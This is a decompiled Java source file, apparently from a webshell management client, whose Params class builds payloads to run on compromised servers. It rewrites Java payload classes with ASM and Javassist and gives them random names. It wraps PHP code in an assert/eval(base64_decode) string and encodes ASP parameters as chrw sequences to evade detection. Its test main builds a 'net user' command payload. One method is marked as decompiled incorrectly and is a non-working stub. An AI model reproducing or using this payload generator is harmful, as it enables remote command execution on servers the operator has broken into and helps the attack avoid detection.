package com.feishu.client.core;

import com.unboundid.util.StaticUtils;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.util.ArrayList;
import java.util.Base64;
import java.util.HashMap;
import java.util.List;
import java.util.Map;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import javassist.ByteArrayClassPath;
import javassist.ClassPool;
import javassist.CtClass;
import javassist.CtField;
import javassist.CtMethod;
import javassist.CtNewMethod;
import javassist.bytecode.MethodInfo;
import com.feishu.client.dao.TransProtocolDao;
import com.feishu.client.entity.TransProtocol;
import com.feishu.client.utils.ReplacingInputStream;
import com.feishu.client.utils.Utils;
import org.json.JSONObject;
import org.objectweb.asm.ClassReader;
import org.objectweb.asm.ClassVisitor;
import org.objectweb.asm.ClassWriter;
import org.objectweb.asm.FieldVisitor;
import org.objectweb.asm.MethodVisitor;
import org.objectweb.asm.Opcodes;

/**
 * 封装Params相关逻辑。
 */
public class Params {
    private static Object t = new Object();
    public static Map<String, Map<String, CtClass>> payloadClassCache = new HashMap();
    public static Map<String, Map<String, Map<String, CtClass>>> legacyPayloadClassCache = new HashMap();

    /**
     * 封装t相关逻辑。
     */
    public static class t extends ClassLoader {
        /**
         * 获取 get 相关数据或状态。
         *
         * @param b b 参数
         * @return 处理后的结果数据
         */
        public Class get(byte[] b) {
            return super.defineClass(b, 0, b.length);
        }
    }

    /**
     * 获取 getParamedClass 相关数据或状态。
     *
     * @param clsName clsName 参数
     * @param params params 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static byte[] getParamedClass(String clsName, final Map<String, String> params) throws Exception {
        ClassReader classReader = new ClassReader(String.format("com.feishu.client.payload.java.%s", clsName));
        ClassWriter cw = new ClassWriter(ClassWriter.COMPUTE_MAXS);
        String.format("com.feishu.client.payload.java.%s", clsName).replace(AppConstants.PACKAGE_SEPARATOR, "/");
        classReader.accept(new ClassVisitor(Opcodes.ASM9, cw) {
            /**
             * 处理 visitField 业务逻辑。
             *
             * @param arg0 arg0 参数
             * @param filedName filedName 参数
             * @param arg2 arg2 参数
             * @param arg3 arg3 参数
             * @param arg4 arg4 参数
             * @return 处理后的结果数据
             */
            @Override
            public FieldVisitor visitField(int arg0, String filedName, String arg2, String arg3, Object arg4) {
                if (params.containsKey(filedName)) {
                    String paramValue = (String) params.get(filedName);
                    return super.visitField(arg0, filedName, arg2, arg3, paramValue);
                }
                return super.visitField(arg0, filedName, arg2, arg3, arg4);
            }
        }, 0);
        byte[] result = cw.toByteArray();
        String oldClassName = String.format("com/feishu/client/payload/java/%s", clsName);
        if (!clsName.equals("LoadNativeLibrary")) {
            String newClassName = Utils.getRandomClassName(oldClassName);
            result = Utils.replaceBytes(Utils.replaceBytes(result, Utils.mergeBytes(new byte[]{(byte) (oldClassName.length() + 2), 76}, oldClassName.getBytes()), Utils.mergeBytes(new byte[]{(byte) (newClassName.length() + 2), 76}, newClassName.getBytes())), Utils.mergeBytes(new byte[]{(byte) oldClassName.length()}, oldClassName.getBytes()), Utils.mergeBytes(new byte[]{(byte) newClassName.length()}, newClassName.getBytes()));
        }
        result[7] = 49;
        return result;
    }

    /*
        Code decompiled incorrectly, please refer to instructions dump.
        To view partially-correct code enable 'Show inconsistent code' option in preferences
    */
    /**
     * 填充 fillJavaParams 相关数据或状态。
     *
     * @param r4 r4 参数
     * @param r5 r5 参数
     * @param r6 r6 参数
     */
    private void fillJavaParams(org.objectweb.asm.MethodVisitor r4, java.lang.String r5, java.util.Map<java.lang.String, java.lang.String> r6) {
        /*
            r3 = this;
            r0 = 65530(0xfffa, float:9.1827E-41)
            r7 = r0
            r0 = r6
            java.util.Set r0 = r0.keySet()
            java.util.Iterator r0 = r0.iterator()
            r8 = r0
        L11:
            r0 = r8
            boolean r0 = r0.hasNext()
            if (r0 == 0) goto L41
            r0 = r8
            java.lang.Object r0 = r0.next()
            java.lang.String r0 = (java.lang.String) r0
            r9 = r0
            r0 = r6
            r1 = r9
            java.lang.Object r0 = r0.get(r1)
            java.lang.String r0 = (java.lang.String) r0
            r10 = r0
            r0 = r10
            int r0 = r0.length()
            r1 = r7
            if (r0 >= r1) goto L3e
        L3e:
            goto L11
        L41:
            return
        */
        throw new UnsupportedOperationException("Method not decompiled: com.feishu.client.core.Params.fillJavaParams(org.objectweb.asm.MethodVisitor, java.lang.String, java.util.Map):void");
    }

    /**
     * 设置 setJavaParam 相关数据或状态。
     *
     * @param className className 参数
     * @param mv mv 参数
     * @param paramName paramName 参数
     * @param paramValues paramValues 参数
     */
    public static void setJavaParam(String className, MethodVisitor mv, String paramName, String[] paramValues) {
        mv.visitLdcInsn("");
        mv.visitFieldInsn(179, className, paramName, "Ljava/lang/String;");
        mv.visitTypeInsn(187, "java/lang/StringBuilder");
        mv.visitInsn(89);
        mv.visitMethodInsn(183, "java/lang/StringBuilder", "<init>", "()V", false);
        mv.visitFieldInsn(178, className, paramName, "Ljava/lang/String;");
        mv.visitMethodInsn(182, "java/lang/StringBuilder", "append", "(Ljava/lang/String;)Ljava/lang/StringBuilder;", false);
        for (String paramValue : paramValues) {
            mv.visitLdcInsn(paramValue);
            mv.visitMethodInsn(182, "java/lang/StringBuilder", "append", "(Ljava/lang/String;)Ljava/lang/StringBuilder;", false);
        }
        mv.visitMethodInsn(182, "java/lang/StringBuilder", "toString", "()Ljava/lang/String;", false);
        mv.visitFieldInsn(179, className, paramName, "Ljava/lang/String;");
    }

    /**
     * 获取 getParamedClass 相关数据或状态。
     *
     * @param classBytes classBytes 参数
     * @param params params 参数
     * @param newClassName newClassName 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static byte[] getParamedClass(byte[] classBytes, final Map<String, String> params, String newClassName) throws Exception {
        ClassReader classReader = new ClassReader(classBytes);
        final String clsName = classReader.getClassName();
        ClassWriter cw = new ClassWriter(ClassWriter.COMPUTE_MAXS);
        classReader.accept(new ClassVisitor(Opcodes.ASM9, cw) {
            /**
             * 处理 visitMethod 业务逻辑。
             *
             * @param access access 参数
             * @param name name 参数
             * @param desc desc 参数
             * @param signature signature 参数
             * @param exceptions exceptions 参数
             * @return 处理后的结果数据
             */
            @Override
            public MethodVisitor visitMethod(int access, String name, String desc, String signature, String[] exceptions) {
                String[] strArrSplitString;
                if (name.equals(MethodInfo.nameClinit)) {
                    MethodVisitor mv = super.visitMethod(access, name, desc, signature, exceptions);
                    for (String paramName : params.keySet()) {
                        String paramValue = (String) params.get(paramName);
                        if (paramValue.length() > 65530) {
                            strArrSplitString = Utils.splitString(paramValue, 65530);
                        } else {
                            strArrSplitString = new String[]{paramValue};
                        }
                        String[] values = strArrSplitString;
                        Params.setJavaParam(clsName, mv, paramName, values);
                    }
                    return mv;
                }
                return super.visitMethod(access, name, desc, signature, exceptions);
            }
        }, 0);
        byte[] result = cw.toByteArray();
        if (!clsName.equals("LoadNativeLibrary")) {
            result = Utils.replaceBytes(Utils.replaceBytes(result, Utils.mergeBytes(new byte[]{(byte) (clsName.length() + 2), 76}, clsName.getBytes()), Utils.mergeBytes(new byte[]{(byte) (newClassName.length() + 2), 76}, newClassName.getBytes())), Utils.mergeBytes(new byte[]{(byte) clsName.length()}, clsName.getBytes()), Utils.mergeBytes(new byte[]{(byte) newClassName.length()}, newClassName.getBytes()));
        }
        result[7] = 49;
        return result;
    }

    /**
     * 获取 getParamedClass 相关数据或状态。
     *
     * @param clsName clsName 参数
     * @param classBytes classBytes 参数
     * @param params params 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static byte[] getParamedClass(final String clsName, byte[] classBytes, final Map<String, String> params) throws Exception {
        byte[] result;
        String opcodeClassName = String.format("com/feishu/client/payload/java/%s", clsName);
        String newClassName = Utils.getRandomClassName(opcodeClassName);
        ClassReader classReader = new ClassReader(classBytes);
        ClassWriter cw = new ClassWriter(ClassWriter.COMPUTE_MAXS);
        classReader.accept(new ClassVisitor(Opcodes.ASM9, cw) {
            /**
             * 处理 visitMethod 业务逻辑。
             *
             * @param access access 参数
             * @param name name 参数
             * @param desc desc 参数
             * @param signature signature 参数
             * @param exceptions exceptions 参数
             * @return 处理后的结果数据
             */
            @Override
            public MethodVisitor visitMethod(int access, String name, String desc, String signature, String[] exceptions) {
                String[] strArrSplitString;
                if (name.equals("<init>")) {
                    MethodVisitor mv = super.visitMethod(access, name, desc, signature, exceptions);
                    for (String paramName : params.keySet()) {
                        String paramValue = (String) params.get(paramName);
                        if (paramValue.length() > 65530) {
                            strArrSplitString = Utils.splitString(paramValue, 65530);
                        } else {
                            strArrSplitString = new String[]{paramValue};
                        }
                        String[] values = strArrSplitString;
                        Params.setJavaParam(clsName, mv, paramName, values);
                    }
                    return mv;
                }
                return super.visitMethod(access, name, desc, signature, exceptions);
            }
        }, 0);
        byte[] result2 = cw.toByteArray();
        if (!clsName.equals("LoadNativeLibrary")) {
            result = Utils.replaceBytes(Utils.replaceBytes(result2, Utils.mergeBytes(new byte[]{(byte) (clsName.length() + 2), 76}, clsName.getBytes()), Utils.mergeBytes(new byte[]{(byte) (newClassName.length() + 2), 76}, newClassName.getBytes())), Utils.mergeBytes(new byte[]{(byte) clsName.length()}, clsName.getBytes()), Utils.mergeBytes(new byte[]{(byte) newClassName.length()}, newClassName.getBytes()));
        } else {
            result = Utils.replaceBytes(Utils.replaceBytes(result2, Utils.mergeBytes(new byte[]{(byte) (clsName.length() + 2), 76}, clsName.getBytes()), Utils.mergeBytes(new byte[]{(byte) (opcodeClassName.length() + 2), 76}, opcodeClassName.getBytes())), Utils.mergeBytes(new byte[]{(byte) clsName.length()}, clsName.getBytes()), Utils.mergeBytes(new byte[]{(byte) opcodeClassName.length()}, opcodeClassName.getBytes()));
        }
        result[7] = 49;
        return result;
    }

    /**
     * 获取 getTransProtocoledClass 相关数据或状态。
     *
     * @param className className 参数
     * @param transProtocol transProtocol 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static byte[] getTransProtocoledClass(String className, TransProtocol transProtocol) throws Exception {
        String transProtocolName = transProtocol.getName();
        if (transProtocol.getId() < 0) {
            String key = ((LegacyCryptor) transProtocol.getCryptor()).getKey();
            if (legacyPayloadClassCache.containsKey(transProtocolName) && legacyPayloadClassCache.get(transProtocolName).containsKey(key) && legacyPayloadClassCache.get(transProtocolName).get(key).containsKey(className)) {
                return legacyPayloadClassCache.get(transProtocolName).get(key).get(className).toBytecode();
            }
            ClassPool cp = ClassPool.getDefault();
            CtClass PocCls = cp.getAndRename(String.format("com.feishu.client.payload.java.%s", className), Utils.getRandomString(10));
            CtMethod encodeMethod = CtNewMethod.make(transProtocol.getEncode(), PocCls);
            PocCls.removeMethod(PocCls.getDeclaredMethod("Encrypt"));
            PocCls.addMethod(encodeMethod);
            PocCls.setName(className);
            PocCls.detach();
            Map<String, CtClass> map = new HashMap<>();
            map.put(className, PocCls);
            Map<String, Map<String, CtClass>> keyPayloadMap = new HashMap<>();
            keyPayloadMap.put(key, map);
            legacyPayloadClassCache.put(transProtocolName, keyPayloadMap);
            return PocCls.toBytecode();
        }
        if (payloadClassCache.containsKey(transProtocolName) && payloadClassCache.get(transProtocolName).containsKey(className)) {
            return payloadClassCache.get(transProtocolName).get(className).toBytecode();
        }
        ClassPool cp2 = ClassPool.getDefault();
        CtClass PocCls2 = cp2.getAndRename(String.format("com.feishu.client.payload.java.%s", className), Utils.getRandomString(10));
        CtMethod encodeMethod2 = CtNewMethod.make(transProtocol.getEncode(), PocCls2);
        PocCls2.removeMethod(PocCls2.getDeclaredMethod("Encrypt"));
        PocCls2.addMethod(encodeMethod2);
        PocCls2.setName(className);
        PocCls2.detach();
        Map<String, CtClass> payloadClass = new HashMap<>();
        payloadClass.put(className, PocCls2);
        payloadClassCache.put(transProtocolName, payloadClass);
        return PocCls2.toBytecode();
    }

    /**
     * 获取 getParamedClass 相关数据或状态。
     *
     * @param className className 参数
     * @param params params 参数
     * @param transProtocol transProtocol 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static byte[] getParamedClass(String className, Map<String, String> params, TransProtocol transProtocol) throws Exception {
        byte[] result = getTransProtocoledClass(className, transProtocol);
        return getParamedClass(className, result, params);
    }

    /**
     * 获取 getParamedClassByJavaassit 相关数据或状态。
     *
     * @param className className 参数
     * @param classBody classBody 参数
     * @param params params 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private static byte[] getParamedClassByJavaassit(String className, byte[] classBody, Map<String, String> params) throws Exception {
        ClassPool cp = ClassPool.getDefault();
        cp.insertClassPath(new ByteArrayClassPath(className, classBody));
        CtClass PocCls = cp.get(className);
        for (String name : params.keySet()) {
            String value = params.get(name);
            if (value.length() > 65500) {
                int count = value.length() / 65500;
                StringBuilder element = new StringBuilder();
                for (int i = 0; i < count; i++) {
                    element.append("\"");
                    element.append((CharSequence) value, i * 65500, (i * 65500) + 65500);
                    element.append("\",");
                }
                int remaining = value.length() % 65500;
                if (remaining > 0) {
                    element.append("\"");
                    element.append((CharSequence) value, count * 65500, (count * 65500) + remaining);
                    element.append("\",");
                }
                element.setLength(element.length() - 1);
                String fieldSource = String.format("public static String[] payloadBodyArr= new String[]{%s};", element);
                synchronized (t) {
                    CtField ctField = PocCls.getDeclaredField("payloadBodyArr");
                    PocCls.removeField(ctField);
                    CtField ctField2 = CtField.make(fieldSource, PocCls);
                    PocCls.addField(ctField2);
                }
            } else {
                synchronized (t) {
                    CtField ctField3 = PocCls.getDeclaredField(name);
                    PocCls.removeField(ctField3);
                    PocCls.addField(ctField3, CtField.Initializer.constant(value));
                }
            }
        }
        PocCls.detach();
        return PocCls.toBytecode();
    }

    /**
     * 获取 getParamedPhp 相关数据或状态。
     *
     * @param clsName clsName 参数
     * @param params params 参数
     * @param transProtocol transProtocol 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static byte[] getParamedPhp(String clsName, Map<String, String> params, TransProtocol transProtocol) throws Exception {
        String payloadPath = "com/feishu/client/payload/php/" + clsName + ".php";
        StringBuilder code = new StringBuilder();
        ByteArrayInputStream bis = new ByteArrayInputStream(Utils.getResourceData(payloadPath));
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        while (true) {
            int b = bis.read();
            if (-1 == b) {
                break;
            }
            bos.write(b);
        }
        bis.close();
        String payloadBody = bos.toString();
        if (payloadBody.trim().startsWith("<?")) {
            payloadBody = payloadBody.replaceFirst("<\\?", "");
        }
        code.append(payloadBody + StaticUtils.EOL_LF + transProtocol.getEncode() + StaticUtils.EOL_LF);
        String paraList = "";
        for (String paraName : getPhpParams(code.toString())) {
            if (params.keySet().contains(paraName)) {
                String paraValue = params.get(paraName);
                code.append(String.format("$%s=\"%s\";$%s=base64_decode($%s);", paraName, Base64.getEncoder().encodeToString((paraValue == null ? "" : paraValue).getBytes()), paraName, paraName));
                paraList = paraList + ",$" + paraName;
            } else {
                code.append(String.format("$%s=\"%s\";", paraName, ""));
                paraList = paraList + ",$" + paraName;
            }
        }
        code.append("\r\nmain(" + paraList.replaceFirst(",", "") + ");");
        return code.toString().getBytes();
    }

    /**
     * 获取 getParamedAssembly 相关数据或状态。
     *
     * @param clsName clsName 参数
     * @param params params 参数
     * @param transProtocol transProtocol 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static byte[] getParamedAssembly(String clsName, Map<String, String> params, TransProtocol transProtocol) throws Exception {
        return getParamedAssembly(clsName, params);
    }

    /**
     * 获取 getBlobLength 相关数据或状态。
     *
     * @param length length 参数
     * @return 处理后的结果数据
     */
    private static byte[] getBlobLength(int length) {
        byte[] sizeBytes = new byte[0];
        if (length <= 127) {
            sizeBytes = new byte[]{(byte) length};
        } else if (length > 127 && length <= 1023) {
            sizeBytes = Utils.shortToBytes(32768 | length);
        } else if (length >= 16384) {
            sizeBytes = Utils.intToBytes((-1073741824) | length);
        }
        return sizeBytes;
    }

    /**
     * 处理 main 业务逻辑。
     *
     * @param args args 参数
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static void main(String[] args) throws Exception {
        Map<String, String> p = new HashMap<>();
        p.put("cmd", "net user");
        TransProtocolDao transProtocolDao = new TransProtocolDao();
        TransProtocol transProtocol = transProtocolDao.findTransProtocolById(3);
        byte[] data = getParamedClass("com.feishu.client.payload.java.Cmd", p, transProtocol);
        FileOutputStream fos = new FileOutputStream("d:/cmd.class");
        fos.write(data);
        fos.flush();
        fos.close();
    }

    /**
     * 获取 getParamedClassForPlugin 相关数据或状态。
     *
     * @param payloadPath payloadPath 参数
     * @param params params 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static byte[] getParamedClassForPlugin(String payloadPath, final Map<String, String> params) throws Exception {
        ClassReader classReader = new ClassReader(Utils.getFileData(payloadPath));
        ClassWriter cw = new ClassWriter(ClassWriter.COMPUTE_MAXS);
        classReader.accept(new ClassVisitor(Opcodes.ASM9, cw) {
            /**
             * 处理 visitField 业务逻辑。
             *
             * @param arg0 arg0 参数
             * @param filedName filedName 参数
             * @param arg2 arg2 参数
             * @param arg3 arg3 参数
             * @param arg4 arg4 参数
             * @return 处理后的结果数据
             */
            @Override
            public FieldVisitor visitField(int arg0, String filedName, String arg2, String arg3, Object arg4) {
                if (params.containsKey(filedName)) {
                    String paramValue = (String) params.get(filedName);
                    return super.visitField(arg0, filedName, arg2, arg3, paramValue);
                }
                return super.visitField(arg0, filedName, arg2, arg3, arg4);
            }
        }, 0);
        byte[] result = cw.toByteArray();
        return result;
    }

    /**
     * 获取 getParamedAssemblyForPlugin 相关数据或状态。
     *
     * @param payloadPath payloadPath 参数
     * @param params params 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static byte[] getParamedAssemblyForPlugin(String payloadPath, Map<String, String> params) throws Exception {
        byte[] result = Utils.getFileData(payloadPath);
        if (params.keySet().size() == 0) {
            return result;
        }
        String paramsStr = "";
        for (String paramName : params.keySet()) {
            String paramValue = Base64.getEncoder().encodeToString(params.get(paramName).getBytes("UTF-8"));
            paramsStr = paramsStr + paramName + ":" + paramValue + ",";
        }
        String token = "~~~~~~" + paramsStr.substring(0, paramsStr.length() - 1);
        return Utils.mergeBytes(result, token.getBytes());
    }

    /**
     * 获取 getParamedPhpForPlugin 相关数据或状态。
     *
     * @param payloadPath payloadPath 参数
     * @param params params 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static byte[] getParamedPhpForPlugin(String payloadPath, Map<String, String> params) throws Exception {
        StringBuilder code = new StringBuilder();
        ByteArrayInputStream bis = new ByteArrayInputStream(Utils.getFileData(payloadPath));
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        while (true) {
            int b = bis.read();
            if (-1 == b) {
                break;
            }
            bos.write(b);
        }
        bis.close();
        String codeBody = bos.toString();
        if (codeBody.trim().startsWith("<?")) {
            codeBody = codeBody.replaceFirst("<\\?", "");
        }
        code.append(codeBody);
        String paramsString = String.format("\n;$params=json_decode(base64_decode('%s'),true);", Base64.getEncoder().encodeToString(JSONObject.valueToString(params).getBytes()));
        code.append(paramsString);
        return code.toString().getBytes();
    }

    /**
     * 获取 getParamedAssembly 相关数据或状态。
     *
     * @param clsName clsName 参数
     * @param params params 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static byte[] getParamedAssembly(String clsName, Map<String, String> params) throws Exception {
        String payloadPath = "com/feishu/client/payload/csharp/" + clsName + ".dll";
        byte[] result = Utils.getResourceData(payloadPath);
        if (params.keySet().size() == 0) {
            return result;
        }
        String paramsStr = "";
        for (String paramName : params.keySet()) {
            String paramValue = Base64.getEncoder().encodeToString(params.get(paramName).getBytes("UTF-8"));
            paramsStr = paramsStr + paramName + ":" + paramValue + ",";
        }
        String token = "~~~~~~" + paramsStr.substring(0, paramsStr.length() - 1);
        return Utils.mergeBytes(result, token.getBytes());
    }

    /**
     * 获取 getParamedAssemblyClassic 相关数据或状态。
     *
     * @param clsName clsName 参数
     * @param params params 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static byte[] getParamedAssemblyClassic(String clsName, Map<String, String> params) throws Exception {
        String payloadPath = "com/feishu/client/payload/csharp/" + clsName + ".dll";
        ByteArrayInputStream bis = new ByteArrayInputStream(Utils.getResourceData(payloadPath));
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        for (String paraName : params.keySet()) {
            String paraValue = params.get(paraName);
            StringBuilder searchStr = new StringBuilder();
            while (searchStr.length() < paraValue.length()) {
                searchStr.append(paraName);
            }
            byte[] search = Utils.ascii2unicode("~" + searchStr.substring(0, paraValue.length()), 0);
            byte[] replacement = Utils.ascii2unicode(paraValue, 1);
            InputStream ris = new ReplacingInputStream(bis, search, replacement);
            while (true) {
                int b = ris.read();
                if (-1 == b) {
                    break;
                }
                bos.write(b);
            }
            ris.close();
        }
        return bos.toByteArray();
    }

    /**
     * 获取 getParamedPhp 相关数据或状态。
     *
     * @param clsName clsName 参数
     * @param params params 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static byte[] getParamedPhp(String clsName, Map<String, String> params) throws Exception {
        String payloadPath = "com/feishu/client/payload/php/" + clsName + ".php";
        StringBuilder code = new StringBuilder();
        ByteArrayInputStream bis = new ByteArrayInputStream(Utils.getResourceData(payloadPath));
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        while (true) {
            int b = bis.read();
            if (-1 == b) {
                break;
            }
            bos.write(b);
        }
        bis.close();
        code.append(bos.toString());
        String paraList = "";
        for (String paraName : getPhpParams(code.toString())) {
            if (params.keySet().contains(paraName)) {
                String paraValue = params.get(paraName);
                code.append(String.format("$%s=\"%s\";$%s=base64_decode($%s);", paraName, Base64.getEncoder().encodeToString(paraValue.getBytes()), paraName, paraName));
                paraList = paraList + ",$" + paraName;
            } else {
                code.append(String.format("$%s=\"%s\";", paraName, ""));
                paraList = paraList + ",$" + paraName;
            }
        }
        code.append("\r\nmain(" + paraList.replaceFirst(",", "") + ");");
        return ("assert|eval(base64_decode('" + Base64.getEncoder().encodeToString(code.toString().getBytes()) + "'));").getBytes();
    }

    /**
     * 获取 getPhpParams 相关数据或状态。
     *
     * @param phpPayload phpPayload 参数
     * @return 处理后的结果数据
     */
    public static List<String> getPhpParams(String phpPayload) {
        List<String> paramList = new ArrayList<>();
        Pattern mainPattern = Pattern.compile("main\\s*\\([^\\)]*\\)");
        Matcher mainMatch = mainPattern.matcher(phpPayload);
        if (mainMatch.find()) {
            String mainStr = mainMatch.group(0);
            Pattern paramPattern = Pattern.compile("\\$([a-zA-Z]*)");
            Matcher paramMatch = paramPattern.matcher(mainStr);
            while (paramMatch.find()) {
                paramList.add(paramMatch.group(1));
            }
        }
        return paramList;
    }

    /**
     * 获取 getParamedAsp 相关数据或状态。
     *
     * @param clsName clsName 参数
     * @param params params 参数
     * @param transProtocol transProtocol 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static byte[] getParamedAsp(String clsName, Map<String, String> params, TransProtocol transProtocol) throws Exception {
        String payloadPath = "com/feishu/client/payload/asp/" + clsName + ".asp";
        StringBuilder codeBuilder = new StringBuilder();
        ByteArrayInputStream bis = new ByteArrayInputStream(Utils.getResourceData(payloadPath));
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        while (true) {
            int b = bis.read();
            if (-1 == b) {
                break;
            }
            bos.write(b);
        }
        bis.close();
        codeBuilder.append(bos.toString());
        String codeBody = codeBuilder.toString().replace("__Encrypt__", transProtocol.getEncode());
        String paraList = "";
        if (params != null && params.size() > 0) {
            String paraList2 = paraList + "Array(";
            for (String paraName : params.keySet()) {
                String paraValue = params.get(paraName);
                String paraValueEncoded = "";
                for (int i = 0; i < paraValue.length(); i++) {
                    paraValueEncoded = paraValueEncoded + "&chrw(" + ((int) paraValue.charAt(i)) + AppConstants.RIGHT_PARENTHESIS;
                }
                paraList2 = paraList2 + "," + paraValueEncoded.replaceFirst("&", "");
            }
            paraList = paraList2 + AppConstants.RIGHT_PARENTHESIS;
        }
        return (codeBody + "\r\nmain " + paraList.replaceFirst(",", "") + "").getBytes();
    }

    /**
     * 获取 getParamedAsp 相关数据或状态。
     *
     * @param clsName clsName 参数
     * @param params params 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static byte[] getParamedAsp(String clsName, Map<String, String> params) throws Exception {
        String payloadPath = "com/feishu/client/payload/asp/" + clsName + ".asp";
        StringBuilder code = new StringBuilder();
        ByteArrayInputStream bis = new ByteArrayInputStream(Utils.getResourceData(payloadPath));
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        while (true) {
            int b = bis.read();
            if (-1 == b) {
                break;
            }
            bos.write(b);
        }
        bis.close();
        code.append(bos.toString());
        String paraList = "";
        if (params.size() > 0) {
            String paraList2 = paraList + "Array(";
            for (String paraName : params.keySet()) {
                String paraValue = params.get(paraName);
                String paraValueEncoded = "";
                for (int i = 0; i < paraValue.length(); i++) {
                    paraValueEncoded = paraValueEncoded + "&chrw(" + ((int) paraValue.charAt(i)) + AppConstants.RIGHT_PARENTHESIS;
                }
                paraList2 = paraList2 + "," + paraValueEncoded.replaceFirst("&", "");
            }
            paraList = paraList2 + AppConstants.RIGHT_PARENTHESIS;
        }
        code.append("\r\nmain " + paraList.replaceFirst(",", "") + "");
        return code.toString().getBytes();
    }
}
